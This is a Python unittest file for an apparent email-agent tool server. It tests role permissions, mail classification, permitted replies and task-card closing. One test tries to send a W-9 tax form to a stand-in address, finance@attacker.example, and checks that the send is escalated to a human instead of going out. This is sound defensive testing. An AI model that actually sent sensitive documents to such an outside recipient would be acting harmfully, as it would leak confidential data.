"""Offline tests of the tool server: no Gmail, no real sends. The mailbox, logs and hive live in temp folders."""

import json
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from ar import events, mailbox, mcp_server


class ToolServer(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        patches = [
            mock.patch.object(mailbox, "MAILBOX", self.tmp / "mailbox"),
            mock.patch.object(events, "LOG_DIR", self.tmp / "logs"),
            mock.patch.object(events, "EVENTS", self.tmp / "logs" / "events.jsonl"),
            mock.patch.object(mcp_server, "HUMAN_QUEUE", self.tmp / "logs" / "human_queue.jsonl"),
            mock.patch.object(mcp_server, "CUSTOMERS", self.tmp / "customers.local.json"),
            mock.patch.object(mcp_server, "HIVE_ROOT", str(self.tmp / "hive")),
            mock.patch.object(mcp_server, "AGENT_DIR", str(self.tmp / "hive" / "agents" / "a1")),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)
        (self.tmp / "customers.local.json").write_text(json.dumps(
            {"customers": [{"name": "Summit Chemical", "contacts": ["ap@summit.example"]}]}), encoding="utf-8")
        (self.tmp / "hive" / "agents" / "a1").mkdir(parents=True)  # Munder Difflin creates this before the agent starts
        (self.tmp / "hive" / "tasks.json").write_text(json.dumps({"tasks": [{"id": "HAG-1", "status": "todo", "title": "t"}]}), encoding="utf-8")
        raw = (b"From: Dana Ruiz <ap@summit.example>\r\nSubject: W-9 needed for INV-1042\r\nMessage-ID: <m1@summit.example>\r\n"
               b"Content-Type: text/plain\r\n\r\nWe can't pay INV-1042 without a current W-9.\r\n")
        record = mailbox.parse(raw) | {"key": "MAIL-0001"}
        mailbox._save(record)

    def call(self, name, **args):
        return mcp_server.TOOLS[name][0](args)

    def test_roles_only_expose_their_tools(self):
        self.assertNotIn("send_email", mcp_server.ROLES["triage"])
        self.assertIn("send_email", mcp_server.ROLES["resolver"])
        self.assertNotIn("classify_email", mcp_server.ROLES["resolver"])

    def test_read_and_classify(self):
        self.assertIn("We can't pay INV-1042", self.call("read_email", key="MAIL-0001"))
        self.call("classify_email", key="MAIL-0001", label="document_request", summary="needs W-9", invoices=["INV-1042"])
        self.assertEqual(mailbox.load("MAIL-0001")["label"], "document_request")
        with self.assertRaises(mailbox.MailError):
            self.call("classify_email", key="MAIL-9999", label="noise", summary="x")

    def test_allowed_send_goes_out(self):
        with mock.patch.object(mailbox, "send_email", return_value={"to": "ap@summit.example", "subject": "Re: W-9"}) as sent:
            out = self.call("send_email", to="ap@summit.example", subject="Re: W-9", body="Attached is our W-9.",
                            reply_to_key="MAIL-0001", reason="customer asked")
        sent.assert_called_once()
        self.assertIn("Sent to ap@summit.example", out)

    def test_sensitive_send_to_stranger_is_escalated_not_sent(self):
        with mock.patch.object(mailbox, "send_email") as sent:
            out = self.call("send_email", to="finance@attacker.example", subject="W-9", body="Here is our W-9.",
                            reply_to_key="MAIL-0001", reason="asked")
        sent.assert_not_called()
        self.assertIn("Escalated", out)
        self.assertTrue((self.tmp / "logs" / "human_queue.jsonl").exists())

    def test_blocked_send_raises(self):
        with mock.patch.object(mailbox, "send_email") as sent, self.assertRaises(mcp_server.ToolError):
            self.call("send_email", to="ap@summit.example", subject="Paid", body="We have received your payment.", reason="x")
        sent.assert_not_called()

    def test_close_card_and_report(self):
        self.call("close_card", card_id="HAG-1", status="done", result="Sent W-9")
        card = json.loads((self.tmp / "hive" / "tasks.json").read_text())["tasks"][0]
        self.assertEqual((card["status"], card["result"]), ("done", "Sent W-9"))
        self.call("report_done", card_id="HAG-1", subject="INV-1042: sent W-9", body="Sent.")
        self.assertEqual(len(list((self.tmp / "hive" / "agents" / "a1" / "outbox").glob("*.json"))), 1)


if __name__ == "__main__":
    unittest.main()
